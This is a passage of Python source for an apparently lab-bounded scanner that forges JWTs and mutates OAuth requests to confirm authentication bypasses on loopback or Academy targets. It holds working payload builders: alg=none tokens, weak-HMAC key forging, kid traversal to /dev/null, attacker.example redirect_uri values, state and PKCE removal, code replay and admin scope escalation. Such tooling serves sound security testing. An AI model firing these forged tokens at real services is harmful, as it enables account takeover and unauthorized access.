"""Bounded active confirmation and replay for JWT and OAuth 2.0 loopback & Academy labs."""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import threading
import time
from dataclasses import dataclass
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
from uuid import uuid4

import httpx

from app.domain.interfaces.llm_client import LLMClientError
from app.domain.models.http_transaction import HttpTransaction
from app.domain.models.jwt_oauth_active import (
    JwtOauthActiveCandidate,
    JwtOauthActiveChange,
    JwtOauthActiveConfirmResponse,
    JwtOauthActiveEvidence,
    JwtOauthActivePlanResponse,
    JwtOauthActiveRequestEvidence,
    JwtOauthActiveResponseEvidence,
    JwtOauthActiveRunResponse,
    JwtOauthActiveRunResult,
    JwtOauthActiveSource,
    JwtOauthMutation,
    JwtOauthVariant,
)
from app.infrastructure.llm.ollama_client import OllamaOutputLimitError
from app.rag.auth_active_output import AuthActiveDecision, AuthActiveOutputError
from app.rag.jwt_oauth_active_prompt import (
    build_jwt_oauth_active_prompt,
    parse_jwt_oauth_active_output,
)
from app.rag.jwt_oauth_query import (
    JwtTokenObservation,
    build_jwt_oauth_observation,
    extract_jwt_locations,
    extract_oauth_params,
)
from app.rag.logic_notes import LogicIndexError
from app.services.active_http_transport import active_http_client, copy_request_headers
from app.services.active_plan_alignment import align_with_analysis
from app.services.authorization_target_policy import is_loopback_or_academy
from app.services.http_normalizer import header_entries, media_type

_MAX_PLANS = 256
_MAX_RUNS = 256
_FALLBACK_WEAK_HMAC_SECRETS = ("secret1", "secret", "changeme")
_COMMON_WEAK_HMAC_SECRETS = (
    "secret1",
    "secret",
    "changeme",
    "password",
    "123456",
    "jwt_secret",
    "supersecret",
    "admin",
    "secretkey",
    "mysecret",
    "key",
    "test",
)
_ATTACKER_ORIGIN = "https://attacker.example"
_SENSITIVE = ("password", "client_secret", "secret", "authorization", "cookie")
_BUG_LOGIC_IDS = {
    "jwt_alg_none": ("LOGIC-JWT-001", "LOGIC-JWT-002"),
    "jwt_unverified_signature": ("LOGIC-JWT-003", "LOGIC-JWT-004"),
    "jwt_weak_hmac_or_alg_confusion": ("LOGIC-JWT-005", "LOGIC-JWT-006"),
    "jwt_header_injection": ("LOGIC-JWT-007", "LOGIC-JWT-008"),
    "jwt_claim_validation": ("LOGIC-JWT-009",),
    "oauth_redirect_uri_bypass": ("LOGIC-OAUTH-001", "LOGIC-OAUTH-002"),
    "oauth_missing_state_csrf": ("LOGIC-OAUTH-003", "LOGIC-OAUTH-004"),
    "oauth_code_pkce_replay": ("LOGIC-OAUTH-005", "LOGIC-OAUTH-006"),
    "oauth_scope_client_trust": ("LOGIC-OAUTH-007", "LOGIC-OAUTH-008"),
}
_RISK_MAP = {
    "jwt_alg_none": {
        "severity": "high",
        "cwe": "CWE-347",
        "cvss_score": 8.1,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    },
    "jwt_unverified_signature": {
        "severity": "high",
        "cwe": "CWE-347",
        "cvss_score": 8.1,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    },
    "jwt_weak_hmac_or_alg_confusion": {
        "severity": "high",
        "cwe": "CWE-347",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    },
    "jwt_header_injection": {
        "severity": "high",
        "cwe": "CWE-347",
        "cvss_score": 8.1,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    },
    "jwt_claim_validation": {
        "severity": "medium",
        "cwe": "CWE-613",
        "cvss_score": 6.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
    },
    "oauth_redirect_uri_bypass": {
        "severity": "medium",
        "cwe": "CWE-601",
        "cvss_score": 6.1,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    },
    "oauth_missing_state_csrf": {
        "severity": "medium",
        "cwe": "CWE-352",
        "cvss_score": 6.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
    },
    "oauth_code_pkce_replay": {
        "severity": "high",
        "cwe": "CWE-287",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    },
    "oauth_scope_client_trust": {
        "severity": "high",
        "cwe": "CWE-269",
        "cvss_score": 7.5,
        "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N",
    },
}


class JwtOauthActiveError(RuntimeError):
    def __init__(self, code: str, message: str):
        self.code = code
        super().__init__(message)


@dataclass(frozen=True)
class _VariantRecord:
    variant_id: str
    label: str
    method: str
    url: str
    headers: tuple[tuple[str, str], ...]
    body: str
    content_type: str
    mutations: list[JwtOauthMutation]
    expected_signal: str
    replay_twice: bool = False
    target_marker: str = ""


@dataclass(frozen=True)
class _PlanRecord:
    plan_id: str
    transaction: HttpTransaction
    candidate: JwtOauthActiveCandidate
    variants: tuple[_VariantRecord, ...]
    selected_variant_ids: tuple[str, ...]
    expires_at: float


class JwtOauthActiveService:
    def __init__(
        self,
        *,
        sender: httpx.Client | None = None,
        timeout_seconds: float = 5.0,
        plan_ttl_seconds: int = 600,
        retrieval=None,
        llm_client=None,
        llm_client_factory=None,
        planner=None,
    ):
        self._sender = sender
        self.timeout_seconds = timeout_seconds
        self.plan_ttl_seconds = plan_ttl_seconds
        self._retrieval = retrieval
        self._model = llm_client
        self._llm_client_factory = llm_client_factory
        self._planner = planner
        self._plans: dict[str, dict[str, _PlanRecord]] = {}
        self._runs: dict[str, JwtOauthActiveRunResponse] = {}
        self._run_variants: dict[str, tuple[_PlanRecord, _VariantRecord]] = {}
        self._lock = threading.RLock()

    def create_plan(
        self,
        transaction: HttpTransaction,
        hypothesis_types: list[str],
    ) -> JwtOauthActivePlanResponse:
        self._validate_target(transaction)
        candidates = self._candidates(transaction, set(hypothesis_types))
        if not candidates:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_NO_CANDIDATE",
                "No JWT or OAuth active mutation candidate is available for this request.",
            )
        (
            ordered,
            selected_candidate_id,
            selected_variant_ids,
            used_logic_ids,
            hypothesis,
            decision_reason,
            sources,
        ) = self._decide(transaction, candidates)
        ordered, selected_candidate_id, selected_variant_ids, decision_reason = (
            align_with_analysis(
                ordered,
                selected_candidate_id,
                selected_variant_ids,
                decision_reason,
                hypothesis_types,
            )
        )
        plan_id = str(uuid4())
        now = time.time()
        with self._lock:
            self._expire_plans_locked(now)
            self._plans[plan_id] = {
                candidate.candidate_id: _PlanRecord(
                    plan_id=plan_id,
                    transaction=transaction,
                    candidate=candidate,
                    variants=tuple(variants),
                    selected_variant_ids=tuple(
                        selected_variant_ids
                        if candidate.candidate_id == selected_candidate_id
                        else [variant.variant_id for variant in variants]
                    ),
                    expires_at=now + self.plan_ttl_seconds,
                )
                for candidate, variants in ordered
            }
            if len(self._plans) > _MAX_PLANS:
                oldest = list(self._plans)[: len(self._plans) - _MAX_PLANS]
                for key in oldest:
                    self._plans.pop(key, None)
        return JwtOauthActivePlanResponse(
            plan_id=plan_id,
            expires_in_seconds=self.plan_ttl_seconds,
            candidates=[candidate for candidate, _variants in ordered],
            selected_candidate_id=selected_candidate_id,
            selected_variant_ids=selected_variant_ids,
            used_logic_ids=used_logic_ids,
            hypothesis=hypothesis,
            decision_reason=decision_reason,
            retrieved_sources=sources,
            preview=(
                "JWT and OAuth active testing sends bounded, allowlisted mutations "
                "to loopback targets only. Confirm Execution replays any winning variant."
            ),
        )

    def start_run(
        self,
        plan_id: str,
        candidate_id: str,
        user_confirmed: bool,
    ) -> JwtOauthActiveRunResponse:
        if not user_confirmed:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_CONFIRMATION_REQUIRED",
                "JWT and OAuth active testing requires explicit confirmation.",
            )
        record = self._record(plan_id, candidate_id)
        run_id = str(uuid4())
        try:
            by_id = {variant.variant_id: variant for variant in record.variants}
            variants = [
                by_id[variant_id]
                for variant_id in record.selected_variant_ids
                if variant_id in by_id
            ] or list(record.variants)
            tested_variant_ids: list[str] = []
            evidence: list[JwtOauthActiveEvidence] = []
            winning_variant: _VariantRecord | None = None
            explanation = "No selected JWT/OAuth mutation was executed."
            for variant in variants:
                variant_evidence, confirmed, candidate_explanation = (
                    self._execute_variant(record, variant)
                )
                tested_variant_ids.append(variant.variant_id)
                evidence.append(variant_evidence)
                explanation = candidate_explanation
                if confirmed:
                    winning_variant = variant
                    break
            risk = _RISK_MAP[record.candidate.bug_type]
            tested_mutations = [
                mutation
                for variant in record.variants
                if variant.variant_id in tested_variant_ids
                for mutation in variant.mutations
            ]
            result = JwtOauthActiveRunResult(
                final_classification=(
                    "confirmed_bypass"
                    if winning_variant is not None
                    else "not_confirmed"
                ),
                bug_type=record.candidate.bug_type,
                severity=risk["severity"],
                cwe=risk["cwe"],
                cvss_score=risk["cvss_score"],
                cvss_vector=risk["cvss_vector"],
                explanation=explanation,
                mutations=tested_mutations,
                evidence=evidence,
                tested_variant_ids=tested_variant_ids,
                winning_variant_id=(
                    winning_variant.variant_id if winning_variant is not None else None
                ),
                untested_variant_ids=[
                    variant.variant_id
                    for variant in record.variants
                    if variant.variant_id not in tested_variant_ids
                ],
                replanned_variant_ids=[],
            )
            run = JwtOauthActiveRunResponse(
                run_id=run_id,
                plan_id=plan_id,
                state="COMPLETED",
                selected_candidate=record.candidate,
                result=result,
            )
        except (JwtOauthActiveError, httpx.HTTPError, ValueError) as exc:
            run = JwtOauthActiveRunResponse(
                run_id=run_id,
                plan_id=plan_id,
                state="FAILED",
                selected_candidate=record.candidate,
                error=type(exc).__name__,
            )
        with self._lock:
            self._runs[run_id] = run
            selected_variant = next(
                (
                    variant
                    for variant in record.variants
                    if run.result is not None
                    and variant.variant_id == run.result.winning_variant_id
                ),
                record.variants[0],
            )
            self._run_variants[run_id] = (record, selected_variant)
            if len(self._runs) > _MAX_RUNS:
                oldest = list(self._runs)[: len(self._runs) - _MAX_RUNS]
                for key in oldest:
                    self._runs.pop(key, None)
                    self._run_variants.pop(key, None)
        return run

    def get_run(self, run_id: str) -> JwtOauthActiveRunResponse:
        with self._lock:
            run = self._runs.get(run_id)
        if run is None:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_RUN_NOT_FOUND",
                "JWT/OAuth active run was not found.",
            )
        return run

    def confirm(self, run_id: str) -> JwtOauthActiveConfirmResponse:
        run = self.get_run(run_id)
        if run.state != "COMPLETED" or run.result is None:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_NOT_READY",
                "JWT/OAuth active run has no completed result to confirm.",
            )
        with self._lock:
            replay = self._run_variants.get(run_id)
        if replay is None:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_RUN_NOT_FOUND",
                "JWT/OAuth active replay data was not found.",
            )
        record, variant = replay
        evidence, confirmed, explanation = self._execute_variant(record, variant)
        return JwtOauthActiveConfirmResponse(
            run_id=run_id,
            confirmed=confirmed,
            classification="confirmed_bypass" if confirmed else "not_confirmed",
            bug_type=run.result.bug_type,
            severity=run.result.severity,
            cwe=run.result.cwe,
            cvss_score=run.result.cvss_score,
            cvss_vector=run.result.cvss_vector,
            mutations=variant.mutations,
            evidence=[evidence],
            run_evidence=run.result.evidence,
            explanation=explanation,
        )

    def _decide(self, transaction: HttpTransaction, candidates):
        observation = build_jwt_oauth_observation(transaction)
        try:
            hits = (
                self._retrieval.retrieve(transaction)
                if self._retrieval is not None
                else []
            )
        except LogicIndexError as exc:
            raise JwtOauthActiveError(
                "JWT_OAUTH_INDEX_NOT_READY",
                "JWT/OAuth knowledge index is not ready for active planning.",
            ) from exc
        candidate_models = [item[0] for item in candidates]
        if self._planner is not None:
            planned = self._planner(observation, hits, candidate_models)
            if isinstance(planned, AuthActiveDecision):
                decision = planned
            else:
                candidate_id, reason = planned
                selected = next(
                    item
                    for item in candidate_models
                    if item.candidate_id == candidate_id
                )
                decision = AuthActiveDecision(
                    candidate_id=candidate_id,
                    variant_ids=[item.variant_id for item in selected.variants][:3],
                    used_logic_ids=[
                        item.logic_id
                        for item in hits
                        if item.logic_id in selected.source_logic_ids
                    ][:3]
                    or ([hits[0].logic_id] if hits else []),
                    hypothesis=selected.hypothesis or reason,
                    reason=reason,
                )
        else:
            prompt, schema = build_jwt_oauth_active_prompt(
                observation, hits, candidate_models
            )
            try:
                generated = self._client().generate_structured(prompt, schema)
            except OllamaOutputLimitError as exc:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_MODEL_OUTPUT_LIMIT",
                    "Active planner reached the model output limit.",
                ) from exc
            except LLMClientError as exc:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_MODEL_UNAVAILABLE",
                    "Active planner model is unavailable.",
                ) from exc
            try:
                decision = parse_jwt_oauth_active_output(
                    generated.text,
                    {candidate.candidate_id for candidate in candidate_models},
                    {
                        candidate.candidate_id: {
                            variant.variant_id for variant in candidate.variants
                        }
                        for candidate in candidate_models
                    },
                    {hit.logic_id for hit in hits},
                )
            except AuthActiveOutputError as exc:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_MODEL_OUTPUT",
                    f"Active planner returned an invalid decision ({exc.code}).",
                ) from exc
        selected = [
            item for item in candidates if item[0].candidate_id == decision.candidate_id
        ]
        if not selected:
            raise JwtOauthActiveError(
                "JWT_OAUTH_ACTIVE_CANDIDATE_NOT_FOUND",
                "Active planner selected an unknown candidate.",
            )
        ordered = selected + [item for item in candidates if item not in selected]
        sources = [
            JwtOauthActiveSource(
                logic_id=hit.logic_id,
                category=hit.category,
                source_url=hit.source_url,
                score=hit.score,
                mechanism=hit.text,
            )
            for hit in hits
        ]
        return (
            ordered,
            decision.candidate_id,
            decision.variant_ids,
            decision.used_logic_ids,
            decision.hypothesis,
            decision.reason,
            sources,
        )

    def _client(self):
        if self._model is None:
            if self._llm_client_factory is None:
                raise JwtOauthActiveError(
                    "JWT_OAUTH_ACTIVE_MODEL_UNAVAILABLE",
                    "Active planner model is unavailable.",
                )
            self._model = self._llm_client_factory()
        return self._model

    def _execute_variant(
        self, record: _PlanRecord, variant: _VariantRecord
    ) -> tuple[JwtOauthActiveEvidence, bool, str]:
        orig_req = record.transaction.request
        base_resp = self._send_http(
            orig_req.method,
            orig_req.url,
            copy_request_headers(orig_req),
            orig_req.body or "",
        )
        mutated_resp = self._send_http(
            variant.method,
            variant.url,
            list(variant.headers),
            variant.body,
        )
        if variant.replay_twice:
            mutated_resp = self._send_http(
                variant.method,
                variant.url,
                list(variant.headers),
                variant.body,
            )
        confirmed, signals, explanation = _evaluate_response(
            record.candidate.bug_type,
            variant,
            base_resp,
            mutated_resp,
        )
        changes = [
            JwtOauthActiveChange(
                target="request",
                operation="changed" if mut.operation != "remove" else "removed",
                location=", ".join(mut.fields) or "request",
                before=None,
                after=mut.value_preview,
                description=mut.description,
            )
            for mut in variant.mutations
        ]
        evidence = JwtOauthActiveEvidence(
            description=(
                f"Applied variant '{variant.variant_id}' ({variant.label}): "
                + (
                    "bypass signal observed."
                    if confirmed
                    else "mutation was rejected or no bypass signal observed."
                )
            ),
            original_request=_request_evidence(
                orig_req.method,
                orig_req.url,
                copy_request_headers(orig_req),
                orig_req.body or "",
            ),
            original_response=_response_evidence(base_resp),
            request=_request_evidence(
                variant.method, variant.url, list(variant.headers), variant.body
            ),
            response=_response_evidence(mutated_resp),
            changes=changes,
            observed_signals=signals,
        )
        return evidence, confirmed, explanation

    def _send_http(
        self,
        method: str,
        url: str,
        headers: list[tuple[str, str]],
        body: str,
    ) -> httpx.Response:
        if self._sender is not None:
            return self._sender.request(
                method.upper(), url, headers=headers, content=body
            )
        with active_http_client(self.timeout_seconds) as client:
            return client.request(method.upper(), url, headers=headers, content=body)

    def _candidates(
        self, transaction: HttpTransaction, hypothesis_types: set[str]
    ) -> list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]]:
        built: list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]] = []
        jwts = extract_jwt_locations(transaction)
        oauth_params = extract_oauth_params(transaction)
        path = (urlsplit(transaction.request.url).path or "/").lower()

        if jwts:
            token = jwts[0]
            built.extend(self._jwt_candidates(transaction, token))
        if oauth_params or any(
            seg in path for seg in ("/oauth", "/authorize", "/callback", "/token")
        ):
            built.extend(self._oauth_candidates(transaction, oauth_params, path))

        if hypothesis_types:
            matching = [item for item in built if item[0].bug_type in hypothesis_types]
            other = [item for item in built if item[0].bug_type not in hypothesis_types]
            return matching + other
        return built

    def _jwt_candidates(
        self, transaction: HttpTransaction, token: JwtTokenObservation
    ) -> list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]]:
        items: list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]] = []
        elevated = _elevated_payload(token.payload)

        # 1. alg=none
        v_none_1 = _build_jwt(
            {**token.header, "alg": "none"}, dict(token.payload), signature=b""
        )
        v_none_2 = _build_jwt(
            {**token.header, "alg": "None"}, dict(token.payload), signature=b""
        )
        v_none_3 = _build_jwt({**token.header, "alg": "none"}, elevated, signature=b"")
        items.append(
            self._make_jwt_candidate(
                transaction,
                token,
                bug_type="jwt_alg_none",
                label="JWT alg=none signature bypass",
                reason="JWT token present; test whether unsigned alg=none/None tokens are accepted.",
                hypothesis="Server may accept unsecured JWT tokens with alg=none and empty signature.",
                expected_signal="200 OK privileged/authenticated response when alg=none is sent.",
                variants_spec=[
                    (
                        "jwt_alg_none-1-v1",
                        "alg=none keep claims",
                        v_none_1,
                        "set alg=none, empty signature",
                    ),
                    (
                        "jwt_alg_none-1-v2",
                        "alg=None case bypass",
                        v_none_2,
                        "set alg=None, empty signature",
                    ),
                    (
                        "jwt_alg_none-1-v3",
                        "alg=none elevated claims",
                        v_none_3,
                        "set alg=none + elevated role/sub",
                    ),
                ],
            )
        )

        # 2. Unverified signature (claim tampering)
        orig_sig = token.raw_token.rsplit(".", 1)[1]
        v_unv_1 = _build_jwt_raw_sig(token.header, elevated, orig_sig)
        v_unv_2 = _build_jwt_raw_sig(token.header, elevated, "invalidsig")
        v_unv_3 = _build_jwt_raw_sig(token.header, dict(token.payload), "invalidsig")
        items.append(
            self._make_jwt_candidate(
                transaction,
                token,
                bug_type="jwt_unverified_signature",
                label="JWT unverified signature claim tampering",
                reason="JWT token present; test whether tampered payload claims pass without valid signature.",
                hypothesis="Application may decode JWT claims without verifying the cryptographic signature.",
                expected_signal="200 OK elevated/accepted response with invalid signature.",
                variants_spec=[
                    (
                        "jwt_unverified_signature-1-v1",
                        "elevate claims keep signature",
                        v_unv_1,
                        "elevate role/sub with stale signature",
                    ),
                    (
                        "jwt_unverified_signature-1-v2",
                        "elevate claims invalid signature",
                        v_unv_2,
                        "elevate role/sub + invalidsig",
                    ),
                    (
                        "jwt_unverified_signature-1-v3",
                        "corrupt signature only",
                        v_unv_3,
                        "replace signature with invalidsig",
                    ),
                ],
            )
        )

        # 3. Weak HMAC / kid path injection
        alg = str(token.header.get("alg", ""))
        if alg.upper().startswith(("HS", "RS", "PS", "ES")):
            discovered_secret = _discover_weak_hmac_secret(token)
            target_hmac_alg = (
                alg.upper() if alg.upper() in {"HS256", "HS384", "HS512"} else "HS256"
            )
            ordered_secrets: list[str] = []
            if discovered_secret is not None:
                ordered_secrets.append(discovered_secret)
            for candidate_secret in _FALLBACK_WEAK_HMAC_SECRETS:
                if candidate_secret not in ordered_secrets:
                    ordered_secrets.append(candidate_secret)
            weak_specs = []
            for idx, secret in enumerate(ordered_secrets[:3], start=1):
                forged = _sign_hmac(
                    {**token.header, "alg": target_hmac_alg},
                    elevated,
                    secret.encode(),
                    target_hmac_alg,
                )
                note = (
                    f"{target_hmac_alg} signed with offline-verified secret '{secret}'"
                    if secret == discovered_secret
                    else f"{target_hmac_alg} signed with weak secret '{secret}'"
                )
                weak_specs.append(
                    (
                        f"jwt_weak_hmac_or_alg_confusion-1-v{idx}",
                        note,
                        forged,
                        f"sign elevated claims with {target_hmac_alg} secret '{secret}'",
                    )
                )
            items.append(
                self._make_jwt_candidate(
                    transaction,
                    token,
                    bug_type="jwt_weak_hmac_or_alg_confusion",
                    label="JWT weak HMAC secret / algorithm confusion",
                    reason=f"JWT uses {alg}; test bounded weak HMAC keys and HS256 downgrade.",
                    hypothesis="Verifier may rely on a weak HMAC secret or accept HS256 algorithm confusion.",
                    expected_signal="200 OK elevated response with forged HS256 token.",
                    variants_spec=weak_specs,
                )
            )

        if any(k in token.header for k in ("kid", "jku", "jwk", "x5u")):
            kid_token = _sign_hs256(
                {**token.header, "alg": "HS256", "kid": "../../../../dev/null"},
                elevated,
                b"",
            )
            items.append(
                self._make_jwt_candidate(
                    transaction,
                    token,
                    bug_type="jwt_header_injection",
                    label="JWT kid/jwk header injection",
                    reason="JWT header contains key-selection parameters (kid/jku/jwk).",
                    hypothesis="Untrusted kid header traversal to /dev/null may allow empty-key HMAC forgery.",
                    expected_signal="200 OK elevated response using traversed kid.",
                    variants_spec=[
                        (
                            "jwt_header_injection-1-v1",
                            "kid=/dev/null empty HMAC key",
                            kid_token,
                            "set kid=../../../../dev/null and sign HS256 with empty secret",
                        )
                    ],
                )
            )

        if "exp" in token.payload:
            no_exp_payload = {k: v for k, v in token.payload.items() if k != "exp"}
            past_exp_payload = {**token.payload, "exp": 1000000}
            v_exp_1 = _build_jwt_raw_sig(token.header, no_exp_payload, orig_sig)
            v_exp_2 = _build_jwt_raw_sig(token.header, past_exp_payload, orig_sig)
            items.append(
                self._make_jwt_candidate(
                    transaction,
                    token,
                    bug_type="jwt_claim_validation",
                    label="JWT missing/expired exp claim acceptance",
                    reason="JWT carries exp claim; test whether omitted or expired exp is rejected.",
                    hypothesis="Endpoint may fail to enforce exp claim expiration.",
                    expected_signal="200 OK accepted with expired/omitted exp.",
                    variants_spec=[
                        (
                            "jwt_claim_validation-1-v1",
                            "omit exp claim",
                            v_exp_1,
                            "remove exp claim from JWT payload",
                        ),
                        (
                            "jwt_claim_validation-1-v2",
                            "past exp=1000000",
                            v_exp_2,
                            "set exp to past timestamp 1000000",
                        ),
                    ],
                )
            )
        return items

    def _make_jwt_candidate(
        self,
        transaction: HttpTransaction,
        token: JwtTokenObservation,
        *,
        bug_type: str,
        label: str,
        reason: str,
        hypothesis: str,
        expected_signal: str,
        variants_spec: list[tuple[str, str, str, str]],
    ) -> tuple[JwtOauthActiveCandidate, list[_VariantRecord]]:
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        variants: list[_VariantRecord] = []
        variant_models: list[JwtOauthVariant] = []
        for variant_id, v_label, new_jwt, desc in variants_spec:
            method, url, headers, body, ct = _replace_jwt_in_request(
                transaction, token, new_jwt
            )
            mut = JwtOauthMutation(
                variant_id=variant_id,
                operation="set",
                fields=[token.location],
                value_preview="[mutated-jwt]",
                description=desc,
                logic_ids=logic_ids,
            )
            variants.append(
                _VariantRecord(
                    variant_id=variant_id,
                    label=v_label,
                    method=method,
                    url=url,
                    headers=tuple(headers),
                    body=body,
                    content_type=ct,
                    mutations=[mut],
                    expected_signal=expected_signal,
                )
            )
            variant_models.append(
                JwtOauthVariant(
                    variant_id=variant_id,
                    label=v_label,
                    mutations=[mut],
                    body_preview=f"{token.location} -> {v_label}",
                    content_type=ct,
                    expected_signal=expected_signal,
                )
            )
        cand_id = f"{bug_type}-1"
        return (
            JwtOauthActiveCandidate(
                candidate_id=cand_id,
                bug_type=bug_type,
                label=label,
                reason=reason,
                mutations=[v.mutations[0] for v in variant_models],
                variants=variant_models,
                body_preview=variant_models[0].body_preview,
                expected_signal=expected_signal,
                source_logic_ids=logic_ids,
                hypothesis=hypothesis,
            ),
            variants,
        )

    def _oauth_candidates(
        self,
        transaction: HttpTransaction,
        oauth_params: dict[str, str],
        path: str,
    ) -> list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]]:
        items: list[tuple[JwtOauthActiveCandidate, list[_VariantRecord]]] = []

        if "redirect_uri" in oauth_params:
            orig_uri = oauth_params["redirect_uri"]
            parsed = urlsplit(orig_uri)
            base_host = parsed.netloc or "127.0.0.1"
            specs = [
                (
                    "oauth_redirect_uri_bypass-1-v1",
                    "external redirect_uri host",
                    f"{_ATTACKER_ORIGIN}/cb",
                    f"set redirect_uri={_ATTACKER_ORIGIN}/cb",
                    "attacker.example",
                ),
                (
                    "oauth_redirect_uri_bypass-1-v2",
                    "prefix subdomain bypass",
                    f"https://{base_host}.attacker.example/cb",
                    "set redirect_uri prefix-subdomain bypass",
                    "attacker.example",
                ),
                (
                    "oauth_redirect_uri_bypass-1-v3",
                    "path traversal suffix",
                    f"{orig_uri.rstrip('/')}/../../attacker-cb",
                    "append path traversal to redirect_uri",
                    "attacker-cb",
                ),
            ]
            items.append(
                self._make_oauth_param_candidate(
                    transaction,
                    bug_type="oauth_redirect_uri_bypass",
                    label="OAuth redirect_uri validation bypass",
                    reason="redirect_uri parameter present; test whether untrusted URI is accepted.",
                    hypothesis="Server may validate redirect_uri loosely, leaking codes or tokens.",
                    expected_signal="3xx Location redirecting to untrusted URI.",
                    param_name="redirect_uri",
                    operation="set",
                    specs=specs,
                )
            )

        if (
            "state" in oauth_params
            or "code" in oauth_params
            or "/callback" in path
            or "/authorize" in path
        ):
            specs = [
                (
                    "oauth_missing_state_csrf-1-v1",
                    "remove state parameter",
                    None,
                    "remove OAuth state parameter",
                    "",
                ),
                (
                    "oauth_missing_state_csrf-1-v2",
                    "mismatched state parameter",
                    "im-wrong-csrf-state",
                    "set mismatched OAuth state",
                    "",
                ),
                (
                    "oauth_missing_state_csrf-1-v3",
                    "empty state parameter",
                    "",
                    "set empty OAuth state",
                    "",
                ),
            ]
            items.append(
                self._make_oauth_param_candidate(
                    transaction,
                    bug_type="oauth_missing_state_csrf",
                    label="OAuth missing/unvalidated state CSRF",
                    reason="OAuth authorization/callback lacks enforced per-session state.",
                    hypothesis="Callback or authorize endpoint may accept OAuth flow without valid state.",
                    expected_signal="200/302 success without valid state.",
                    param_name="state",
                    operation="remove",
                    specs=specs,
                )
            )

        if (
            "code" in oauth_params
            or "code_verifier" in oauth_params
            or oauth_params.get("grant_type") == "authorization_code"
            or "/token" in path
        ):
            specs_pkce = []
            if "code_verifier" in oauth_params:
                specs_pkce.append(
                    (
                        "oauth_code_pkce_replay-1-v1",
                        "remove code_verifier",
                        None,
                        "remove PKCE code_verifier from /token",
                        "",
                    )
                )
                specs_pkce.append(
                    (
                        "oauth_code_pkce_replay-1-v2",
                        "wrong code_verifier",
                        "invalid-pkce-verifier-000",
                        "set invalid PKCE code_verifier",
                        "",
                    )
                )
            specs_pkce.append(
                (
                    "oauth_code_pkce_replay-1-v3",
                    "replay authorization code twice",
                    "__REPLAY_TWICE__",
                    "replay same authorization code twice",
                    "",
                )
            )
            items.append(
                self._make_oauth_param_candidate(
                    transaction,
                    bug_type="oauth_code_pkce_replay",
                    label="OAuth PKCE bypass / code replay",
                    reason="OAuth code exchange or PKCE verifier parameter detected.",
                    hypothesis="Token endpoint may skip PKCE verification or allow authorization code replay.",
                    expected_signal="200 OK token issuance without valid PKCE or on replay.",
                    param_name="code_verifier"
                    if "code_verifier" in oauth_params
                    else "code",
                    operation="remove",
                    specs=specs_pkce,
                )
            )

        if "scope" in oauth_params or oauth_params.get("response_type") == "token":
            base_scope = oauth_params.get("scope", "openid profile").strip()
            escalated = (
                f"{base_scope} admin".strip()
                if "admin" not in base_scope.split()
                else base_scope
            )
            specs_scope = [
                (
                    "oauth_scope_client_trust-1-v1",
                    "escalate scope with admin",
                    escalated,
                    f"set scope='{escalated}'",
                    "admin",
                ),
                (
                    "oauth_scope_client_trust-1-v2",
                    "set scope='admin write'",
                    "admin write",
                    "set scope='admin write'",
                    "admin",
                ),
            ]
            items.append(
                self._make_oauth_param_candidate(
                    transaction,
                    bug_type="oauth_scope_client_trust",
                    label="OAuth scope escalation / client trust",
                    reason="OAuth scope or implicit token parameter present.",
                    hypothesis="Server may grant requested elevated scope without client authorization.",
                    expected_signal="Granted token/redirect includes admin scope.",
                    param_name="scope",
                    operation="set",
                    specs=specs_scope,
                )
            )
        return items

    def _make_oauth_param_candidate(
        self,
        transaction: HttpTransaction,
        *,
        bug_type: str,
        label: str,
        reason: str,
        hypothesis: str,
        expected_signal: str,
        param_name: str,
        operation: str,
        specs: list[tuple[str, str, str | None, str, str]],
    ) -> tuple[JwtOauthActiveCandidate, list[_VariantRecord]]:
        logic_ids = list(_BUG_LOGIC_IDS[bug_type])
        variants: list[_VariantRecord] = []
        variant_models: list[JwtOauthVariant] = []
        for variant_id, v_label, new_value, desc, marker in specs:
            replay_twice = new_value == "__REPLAY_TWICE__"
            if replay_twice:
                method = transaction.request.method
                url = transaction.request.url
                headers = copy_request_headers(transaction.request)
                body = transaction.request.body or ""
                ct = (
                    media_type(header_entries(transaction.request))
                    or "application/x-www-form-urlencoded"
                )
            else:
                method, url, headers, body, ct = _mutate_oauth_param(
                    transaction, param_name, new_value
                )
            mut_op = "remove" if new_value is None else "set"
            mut = JwtOauthMutation(
                variant_id=variant_id,
                operation=mut_op,
                fields=[param_name],
                value_preview=None if new_value is None else str(new_value),
                description=desc,
                logic_ids=logic_ids,
            )
            variants.append(
                _VariantRecord(
                    variant_id=variant_id,
                    label=v_label,
                    method=method,
                    url=url,
                    headers=tuple(headers),
                    body=body,
                    content_type=ct,
                    mutations=[mut],
                    expected_signal=expected_signal,
                    replay_twice=replay_twice,
                    target_marker=marker,
                )
            )
